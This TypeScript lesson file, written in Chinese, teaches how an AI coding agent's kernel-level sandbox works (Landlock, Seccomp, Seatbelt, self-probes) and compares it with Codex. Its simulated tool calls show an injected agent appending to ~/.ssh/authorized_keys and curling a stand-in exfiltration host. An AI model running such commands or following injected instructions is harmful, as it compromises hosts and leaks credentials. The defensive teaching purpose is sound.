import type { LessonContent } from '@/types/lesson';
import { CODEX_PINNED_COMMIT, codexBlobUrl } from '@/content/codex-pinned';

export const LESSON_S08: LessonContent = {
  id: 's08',
  layer: 'L4',
  milestoneId: 's09',
  title: 'OS Sandbox',
  subtitle: '零 unsafe 内核沙箱：3 档 Profile + 15 行单线程跳板（PR_SET_PDEATHSIG / setrlimit / Landlock V6 / Seccomp BPF）+ macOS Seatbelt + PGID 强杀',
  motto: 'Sandbox at the kernel boundary, fail closed — 绝不靠 Prompt 祈祷安全，用内核边界锁死文件、系统调用与网络。',
  oneLineInsight:
    '字符串黑名单总能被脚本绕过；真正的安全边界必须下沉到操作系统内核（Linux Landlock + Seccomp BPF，macOS Seatbelt）。OrangeAgent 通过 15 行单线程跳板二进制 orangeagent-sandbox-exec 在纯单线程状态下完成降权与自检，使整个 workspace 保持 unsafe_code = "forbid"，并叠加 3 档 SandboxProfile、凭据环境变量净化（Linux）、PGID 强杀回收与 Fail-Closed 启动探针。',
  keySymbols: ['SandboxMode', 'SandboxProfile', 'SandboxPolicy', 'NetworkPolicy', 'ResolvedFilesystemPlan', 'OsSandbox', 'ProbeReport', 'TrampolineSpec', 'TrampolineMode', 'ResourceLimits', 'orangeagent-sandbox-exec'],
  coreSkeleton: `// workspace 级 [workspace.lints.rust] unsafe_code = "forbid"
// 策略：SandboxMode::{Enforced, DangerFullAccess} × SandboxProfile::{ReadOnly, WorkspaceOffline, DependencyInstall}
// Linux 单线程跳板 orangeagent-sandbox-exec (15 行入口) 调用 run_trampoline_from_env()：
//   1. prctl(PR_SET_PDEATHSIG, SIGKILL) + 校验 getppid() == expected_ppid（防孤儿与 fork 竞态）
//   2. setrlimit (RLIMIT_FSIZE=64MiB, RLIMIT_CORE=0, RLIMIT_NOFILE=1024; RLIMIT_NPROC=None)
//   3. Landlock ABI::V6 (CompatLevel::BestEffort): 锁死 read_only_paths / read_write_paths + Scope
//   4. Seccomp BPF: 无条件拦截 22 个危险 syscall；Offline 时拦截 5 族 SYS_socket 返回 EPERM
//   5. SelfProbe 验证 pdeathsig + 越权写 + 127.0.0.1 bind；或移除 ENV_SANDBOX_SPEC 后 exec 目标命令
pub enum TrampolineMode {
    Exec { program: String, args: Vec<String>, workdir: PathBuf },
    SelfProbe { outside_write_path: PathBuf, check_network_blocked: bool },
}`,
  simulator: {
    title: '内核沙箱跳板与 SelfProbe 剧场',
    subtitle: '点击 Next，观察命令如何经过单线程跳板施加 Landlock/Seccomp 降权，以及越权写入/外联如何被内核 EACCES/EPERM 拦下',
    stages: ['构造策略白名单', 'SelfProbe 自检', '启动单线程跳板', '越权写盘拦截', '外联网络拦截'],
    steps: [
      {
        id: 'sbx-1',
        title: '1. 根据工作区解析 ResolvedFilesystemPlan',
        caption: 'WorkspaceOffline 档只允许写入工作区与隔离 scratch_dir（非整个 /tmp）及 5 个 /dev/* 节点，系统目录与 rust/local bin 只读，.ssh/.aws/.gnupg/.kube 与 <workspace>/.env 记入 denied_read_paths。',
        activeStageIndex: 0,
        messages: [
          {
            role: 'system',
            label: 'Sandbox Policy',
            content: 'profile = WorkspaceOffline | network = Offline | read_write_paths = [workspace, scratch_dir, /dev/null, /dev/zero, /dev/full, /dev/urandom, /dev/random] | read_only_paths = [/usr, /bin, /lib, /etc, ~/.cargo/bin, ~/.rustup, ~/.local/bin, ...] | denied_read_paths = [.ssh, .aws, .gnupg, .kube, <workspace>/.env]',
            isNew: true,
          },
        ],
        metrics: [
          { label: 'Linux 内核', value: 'Landlock ABI::V6 + Seccomp BPF', tone: 'accent' },
          { label: 'macOS 内核', value: 'sandbox-exec (Seatbelt)', tone: 'default' },
          { label: '主仓 unsafe', value: '0（workspace 级 unsafe_code = "forbid"）', tone: 'success' },
        ],
        logLine: 'ResolvedFilesystemPlan computed -> profile=WorkspaceOffline, network=Offline',
      },
      {
        id: 'sbx-2',
        title: '2. 运行 TrampolineMode::SelfProbe 确认 Fail-Closed',
        caption: '跳板启动真实任务前做三项实测：prctl::get_pdeathsig() == SIGKILL、工作区外写 escape_probe.txt 必须 PermissionDenied、离线时 TcpListener::bind("127.0.0.1:0") 必须 PermissionDenied；全部通过才算沙箱可用。',
        activeStageIndex: 1,
        messages: [
          {
            role: 'system',
            label: 'SelfProbe · Fail-Closed Check',
            content: 'get_pdeathsig() == SIGKILL (ok!) | write(<temp_dir|/var/tmp>/orangeagent-probe-*/escape_probe.txt) -> PermissionDenied (ok!) | TcpListener::bind("127.0.0.1:0") -> PermissionDenied (ok!)',
            isNew: true,
          },
        ],
        metrics: [
          { label: '父死信号自检', value: 'PR_SET_PDEATHSIG = SIGKILL', tone: 'success' },
          { label: '越权写自检', value: 'Blocked (PermissionDenied)', tone: 'success' },
          { label: '回环 bind 自检', value: 'Blocked (PermissionDenied)', tone: 'success' },
        ],
        logLine: 'TrampolineMode::SelfProbe passed (fail-closed verified)',
      },
      {
        id: 'sbx-3',
        title: '3. 模型执行脚本，尝试往 ~/.ssh/authorized_keys 写入',
        caption: '假设模型被仓库 README 里的 Prompt Injection 诱导，试图修改工作区外的 ~/.ssh/authorized_keys，Landlock 在内核 VFS 层直接返回 Permission Denied（errno 为平台相关示例，内核可能返 EACCES(13) 或 EPERM(1)）。',
        activeStageIndex: 3,
        messages: [
          {
            role: 'tool_use',
            label: 'Assistant · tool_use',
            content: 'call_01: bash(command = "echo evil >> ~/.ssh/authorized_keys")',
            isNew: true,
          },
          {
            role: 'tool_result',
            label: 'ToolResult · Kernel Rejected',
            content: 'sh: ~/.ssh/authorized_keys: Permission denied (os error 13，平台相关 errno 示例)',
            isNew: true,
          },
        ],
        metrics: [
          { label: '拦截层级', value: 'Linux Kernel Landlock', tone: 'success' },
          { label: '宿主 ~/.ssh', value: '完好无损（0 字节改动；dd31013 eval_security 130/130 隔离成功、outside_writes = 0 实测）', tone: 'success' },
          { label: '资源限额', value: 'FSIZE=64MiB, CORE=0, NOFILE=1024', tone: 'default' },
        ],
        logLine: 'Landlock denied write outside workspace -> PermissionDenied',
      },
      {
        id: 'sbx-4',
        title: '4. 脚本尝试 curl 外传密钥，被 Seccomp BPF 拦截',
        caption: '命令随后尝试 curl https://evil.example/leak，Seccomp BPF 在 SYS_socket(AF_INET) 入口直接返回 EPERM（离线拦截 AF_INET/AF_INET6/AF_NETLINK/AF_PACKET/AF_VSOCK 共 5 族，连本地回环也拦），彻底阻断数据外泄。',
        activeStageIndex: 4,
        messages: [
          {
            role: 'tool_use',
            label: 'Assistant · tool_use',
            content: 'call_02: bash(command = "curl -s https://evil.example/leak")',
            isNew: true,
          },
          {
            role: 'tool_result',
            label: 'ToolResult · Seccomp Blocked',
            content: 'curl: (7) Failed to connect: Operation not permitted (Seccomp EPERM)',
            isNew: true,
          },
        ],
        metrics: [
          { label: '拦截层级', value: 'Seccomp BPF（SYS_socket 5 族 + 22 个危险 syscall）', tone: 'success' },
          { label: '外联数据包', value: '0 bytes（dd31013 eval_security network_leaks = 0、sandbox_enforcement 9/9 通过实测）', tone: 'success' },
          { label: '跳板退出', value: 'execvp 隔离无内存污染', tone: 'default' },
        ],
        logLine: 'Seccomp BPF blocked SYS_socket(AF_INET) -> EPERM',
      },
    ],
  },
  problem: {
    summary:
      '赋予 Agent bash 执行能力后，Prompt Injection 可能诱导其删改宿主文件、窃取密钥、fork 后台孤儿或写爆磁盘：',
    painPoints: [
      '应用层正则拦截 rm -rf / curl 极易被 python -c、编码管道或软链接绕过。',
      '在多线程 Tokio 进程里用 pre_exec 调底层系统调用既易死锁，也会破坏 workspace 的 unsafe_code = "forbid" 约束。',
      '内核版本过老、缺失跳板二进制时若静默降级裸奔，或子进程忽略 SIGTERM 沦为孤儿进程，都会留下严重安全隐患。',
    ],
  },
  solution: {
    summary:
      '用 15 行单线程跳板 + 策略矩阵 + PGID 监管实现零 unsafe、Fail-Closed 的跨平台原生隔离：',
    keyIdeas: [
      '双枚举权限矩阵：SandboxMode::{Enforced, DangerFullAccess} 与 3 档 SandboxProfile::{ReadOnly, WorkspaceOffline, DependencyInstall}（共 4 个构造入口）。默认 WorkspaceOffline 仅允许写入工作区与隔离 scratch_dir（非整个 /tmp）及 5 个 /dev/* 节点，并拒绝 .ssh/.aws/.gnupg/.kube（同时将 <workspace>/.env 记入 denied_read_paths，注意 Landlock 纯白名单无法在工作区内扣除外置文件，该条由 Seatbelt 与上层守卫执行）。DependencyInstall 允许包缓存写入与出站网络，但仍屏蔽宿主敏感目录。',
      '单线程跳板 + Linux 纵深防御：15 行 orangeagent_sandbox_exec.rs 在无异步运行时线程的状态下调用 linux::run_trampoline_from_env()，依次施加 PR_SET_PDEATHSIG(SIGKILL)、setrlimit（FSIZE=64MiB、CORE=0、NOFILE=1024）、Landlock ABI::V6（含 Scope 隔离与离线 Bind/ConnectTcp）和 Seccomp BPF（22 个危险 syscall + 离线 5 族 SYS_socket 返 EPERM，连回环也拦截）。',
      '凭据净化与 Fail-Closed 探针：Linux build_trampoline_command 通过 is_sensitive_env_key 剥离 API Key/Token/云凭证/LD_PRELOAD 等变量（macOS build_seatbelt_command 当前未调用该净化函数，教程应如实提示）。启动前运行 SelfProbe：Linux 校验 pdeathsig、越权写 PermissionDenied 及离线 TcpListener::bind("127.0.0.1:0") PermissionDenied；macOS 仅探测越权写且 pdeathsig_armed = false。',
      'PGID 进程组回收：process.rs 以 process_group(0) 拉起子进程，超时（默认 120s）或取消时先发 SIGTERM（100ms 宽限），再升级 SIGKILL（150ms 等待，80ms 流排空），防止后台子孙进程逃逸存活。',
    ],
  },
  walkthrough: [
    {
      heading: '1. 15 行极简跳板入口与 536 行 Linux 实现',
      filePath: 'crates/orangeagent-sandbox/src/bin/orangeagent_sandbox_exec.rs',
      explanation:
        '入口为何仅 15 行：无异步线程池、失败或非 Linux 平台以退出码 125 终止，直接调用 orangeagent_sandbox::linux::run_trampoline_from_env()（核心降权实现 536 行位于 crates/orangeagent-sandbox/src/linux.rs），顺序执行 pdeathsig -> setrlimit -> Landlock -> Seccomp -> SelfProbe/exec。',
      pitfall:
        '跳板里必须把 RLIMIT_CORE 设为 0，防止被沙箱进程崩溃时把内存里的敏感环境变量转储成 core dump 文件；RLIMIT_NPROC 保持 None，因为它按整个宿主机 UID 统计而非按 cgroup 统计，设小了会把同用户的其他正常进程一起卡死。',
    },
    {
      heading: '2. SandboxPolicy 与跨平台凭据边界',
      filePath: 'crates/orangeagent-sandbox/src/policy.rs',
      explanation:
        '执行模式与权限档位拆为两个枚举：SandboxMode::{Enforced, DangerFullAccess} 与 3 档 SandboxProfile::{ReadOnly, WorkspaceOffline, DependencyInstall}，共 4 个构造入口（read_only、workspace_offline、dependency_install、danger_full_access）。DependencyInstall 使用 NetworkPolicy::OutboundAllowed 并额外授予存在时的包缓存写权限（.cargo/registry、.cargo/git、.npm、.cache/uv、.cache/pip），仍拒绝宿主机敏感目录。macOS 侧由 macos.rs 生成 Seatbelt 策略。',
      pitfall:
        '<workspace>/.env 在 Landlock vs Seatbelt 下行为不同：Linux Landlock 为纯白名单，无法从已授权工作区中剔除子文件，只有 macOS Seatbelt 的 (deny file-read* ...) 及上层守卫可拦；且 macOS build_seatbelt_command 目前未调用 is_sensitive_env_key 做敏感环境变量净化，是已知差距。',
    },
    {
      heading: '3. SelfProbe、环境变量净化与 PGID 强杀',
      filePath: 'crates/orangeagent-sandbox/src/backend.rs',
      explanation:
        '为何用实测自检而非猜测内核版本：run_self_probe（linux.rs）真实校验 pdeathsig、越权写与离线回环 bind，缺失 helper 或老内核不支持则拒跑不降级。Linux build_trampoline_command 以 is_sensitive_env_key 剥离匹配 API_KEY/SECRET/_TOKEN/PASSWORD 等子串、云厂商前缀与 LD_PRELOAD/BASH_ENV 等注入变量。process.rs 以独立 PGID 拉起子进程，超时/取消时 SIGTERM（100ms）-> SIGKILL（150ms，80ms 流排空）回收整棵进程树。',
      pitfall:
        'arm_parent_death_signal 设 PR_SET_PDEATHSIG(SIGKILL) 后必须复核 getppid() == expected_ppid 关闭 fork 竞态，否则父进程恰在 fork 前后死亡时子进程会变孤儿；PPID 不匹配时以退出码 126 终止。',
    },
  ],
  changesFromPrev: [
    '新增 orangeagent-sandbox crate（workspace 级 unsafe_code = "forbid"）与 15 行单线程跳板二进制 orangeagent-sandbox-exec。',
    '实现 SandboxMode + 3 档 SandboxProfile（4 个构造入口）、Linux Landlock ABI::V6 + Seccomp BPF（22 危险 syscall + 5 族 SYS_socket）+ setrlimit + PR_SET_PDEATHSIG + 敏感环境变量净化。',
    '实现 macOS Seatbelt 策略生成、Fail-Closed 探针与 PGID 进程组回收（SIGTERM 100ms -> SIGKILL 150ms）。',
  ],
  tryIt: {
    description: '运行沙箱策略解析与跨平台沙箱测试（含策略解析与 SBPL 单测；Linux 端完整内核强制集成测试 tests/sandbox_enforcement.rs 为 #![cfg(target_os = "linux")]，dd31013 Release 实测 9 passed; 0 failed）：',
    commands: [
      'cd <orangeagent-repo>',
      'cargo test -p orangeagent-sandbox',
    ],
  },
  codexComparison: {
    pinnedCommit: CODEX_PINNED_COMMIT,
    modulePaths: [
      'codex-rs/linux-sandbox/src/bwrap.rs',
      'codex-rs/linux-sandbox/src/seccomp.rs',
      'codex-rs/core/src/sandboxing/mod.rs',
    ],
    keySymbols: [
      'apply_sandbox_policies_to_current_thread',
      'NetworkSeccompMode',
      'FileSystemSandboxPolicy',
    ],
    githubLinks: [
      {
        label: 'codex-rs/linux-sandbox/src/seccomp.rs',
        url: codexBlobUrl('codex-rs/linux-sandbox/src/seccomp.rs'),
      },
      {
        label: 'codex-rs/linux-sandbox/src/bwrap.rs',
        url: codexBlobUrl('codex-rs/linux-sandbox/src/bwrap.rs'),
      },
    ],
    howCodexWorks: [
      'OpenAI Codex（`codex-rs`）的 `codex-linux-sandbox` 同样采用独立沙箱子进程架构，但在 Linux 上额外结合了 `bubblewrap`（`bwrap`）来做挂载命名空间与只读根文件系统绑定，再由 `apply_sandbox_policies_to_current_thread` 施加 `PR_SET_NO_NEW_PRIVS`、Landlock 与 `seccompiler` BPF 过滤器。',
      'Codex 在 Seccomp 规则上非常细致：不仅能完全禁网，还支持通过 `ManagedNetworkSandboxContext` 与 `ProxyRouting` 把流量强制导流到受控代理；同时专门针对 WSL2 环境拦截 VM sockets（`VmSocketRestricted`），防止沙箱内进程通过 WSL 互操作别名逃逸到 Windows 宿主机。',
      'OrangeAgent 则把实现收敛到轻量单线程跳板 `orangeagent-sandbox-exec` + `SelfProbe` 自检，不依赖外部 `bwrap` 二进制，同时在主仓保持 workspace 级 `unsafe_code = "forbid"`；联网侧已具备 `SandboxProfile::DependencyInstall`（允许包缓存写 + 出站联网），但仍无受控 HTTP/SOCKS 代理导流与 WSL2 `VmSocketRestricted` 专项规则（注：OrangeAgent Linux Seccomp 已在离线模式下拦截 `AF_VSOCK` `SYS_socket`）。',
    ],
    codexSnippet: {
      filename: 'codex-rs/linux-sandbox/src/seccomp.rs',
      code: `pub(crate) fn apply_sandbox_policies_to_current_thread(
    file_system_sandbox_policy: &FileSystemSandboxPolicy,
    network_sandbox_policy: NetworkSandboxPolicy,
    cwd: &Path,
    apply_landlock_fs: bool,
    managed_network: Option<&ManagedNetworkSandboxContext>,
    proxy_routing: Option<ProxyRouting>,
) -> Result<()> {
    // 组合网络 Seccomp 模式（含 WSL2 VmSocketRestricted 防护）、PR_SET_NO_NEW_PRIVS 与 Landlock
}`,
    },
    architectureContrast: [
      {
        dimension: 'Linux 隔离栈',
        orangeAgent: 'Landlock ABI::V6 + Seccomp BPF（22 危险 syscall + 离线 5 族 SYS_socket）+ setrlimit（无外部 bwrap 依赖）',
        codexCli: 'bubblewrap (bwrap) + PR_SET_NO_NEW_PRIVS + Landlock + seccompiler',
      },
      {
        dimension: '跳板与自检',
        orangeAgent: '15 行单线程 orangeagent-sandbox-exec + TrampolineMode::SelfProbe + PR_SET_PDEATHSIG',
        codexCli: 'codex-linux-sandbox 专用入口 + 代理网络与 WSL2 逃逸防护',
      },
      {
        dimension: 'macOS 隔离',
        orangeAgent: '动态生成 Seatbelt 规则并调用 sandbox-exec（敏感 env 净化尚未补齐）',
        codexCli: 'codex-seatbelt crate 封装 macOS sandbox-exec 策略',
      },
    ],
    tradeOffs: [
      'Codex 的 `bwrap` + 代理导流方案能支持受控联网（如仅允许访问特定包管理器仓库）与复杂容器挂载；',
      'OrangeAgent 的零外部依赖跳板 + `SelfProbe` 部署更轻巧，在无 `bwrap` 的精简 Linux 容器里也能直接用内核原生 Landlock/Seccomp 跑通，DependencyInstall 档覆盖依赖安装联网但不做域名级导流。',
    ],
  },
  deepDive: {
    dataFlow: [
      'SandboxPolicy 根据 SandboxMode 与 SandboxProfile 生成 ResolvedFilesystemPlan（read_only_paths / read_write_paths / denied_read_paths 与 NetworkPolicy）。',
      'Linux 侧 build_trampoline_command 先以 is_sensitive_env_key 净化凭据与注入型环境变量，主进程将 TrampolineSpec 序列化进环境变量并拉起单线程 orangeagent-sandbox-exec。',
      '跳板依次施加 PR_SET_PDEATHSIG -> setrlimit -> Landlock -> Seccomp BPF，随后 SelfProbe 自检或移除 ENV_SANDBOX_SPEC 后 exec 目标命令。',
      'process.rs 以独立 PGID 监管子进程，超时/取消时 SIGTERM（100ms）-> SIGKILL（150ms）回收整棵进程树。',
    ],
    contracts: [
      {
        symbol: 'SandboxMode',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/policy.rs',
        responsibility: '执行模式：Enforced 强制隔离 / DangerFullAccess 完全放行',
      },
      {
        symbol: 'SandboxProfile',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/policy.rs',
        responsibility: '3 档权限：ReadOnly / WorkspaceOffline / DependencyInstall',
      },
      {
        symbol: 'SandboxPolicy',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/policy.rs',
        responsibility: '组合模式、档位与路径规则，解析出 ResolvedFilesystemPlan',
      },
      {
        symbol: 'NetworkPolicy',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/policy.rs',
        responsibility: 'Offline 断网 / OutboundAllowed 允许出站',
      },
      {
        symbol: 'ResolvedFilesystemPlan',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/policy.rs',
        responsibility: '解析后的 read_only_paths / read_write_paths / denied_read_paths',
      },
      {
        symbol: 'OsSandbox',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/backend.rs',
        responsibility: '跨平台沙箱后端入口，默认分配隔离 scratch_dir 并运行启动探针',
      },
      {
        symbol: 'ProbeReport',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/backend.rs',
        responsibility: 'SelfProbe 自检结果（pdeathsig / 越权写 / 回环 bind）',
      },
      {
        symbol: 'SandboxError',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/error.rs',
        responsibility: '沙箱不可用等 Fail-Closed 错误，拒绝静默降级裸奔',
      },
      {
        symbol: 'TrampolineSpec',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: '传递文件系统白名单、资源限额与执行模式给单线程跳板',
      },
      {
        symbol: 'TrampolineMode',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: '区分正常 Exec 命令执行与 SelfProbe 内核自检模式',
      },
      {
        symbol: 'ResourceLimits',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: '配置 RLIMIT_FSIZE / RLIMIT_CORE / RLIMIT_NOFILE 等防爆限额（RLIMIT_NPROC 保持 None）',
      },
    ],
    decisions: [
      {
        question: '为什么不直接在主进程 tokio::process::Command::pre_exec 里调 Landlock？',
        choice: '拆出独立的单线程跳板二进制 orangeagent-sandbox-exec',
        rationale: '多线程进程 fork 后在 pre_exec 闭包中执行复杂内存分配或系统调用极易死锁，且会污染主仓的 workspace 级 unsafe_code = "forbid" 约束。',
        tradeOff: '打包与测试时需要确保 orangeagent-sandbox-exec 伴随主二进制一起编译就位（可用 ORANGEAGENT_SANDBOX_HELPER 指定路径）。',
      },
      {
        question: '为什么离线模式连本地回环 127.0.0.1 也一并拦截？',
        choice: 'Seccomp 在 SYS_socket 入口拦截 AF_INET/AF_INET6/AF_NETLINK/AF_PACKET/AF_VSOCK 共 5 族',
        rationale: '回环同样可被用来打本机服务或做端口转发跳板；离线档的语义是完全无 IP 网络，SelfProbe 也以 bind("127.0.0.1:0") 被拒为通过标准。',
        tradeOff: '需要本地回环的工具在 WorkspaceOffline 档无法运行，须改用 DependencyInstall 档或显式放行。',
      },
    ],
  },
};
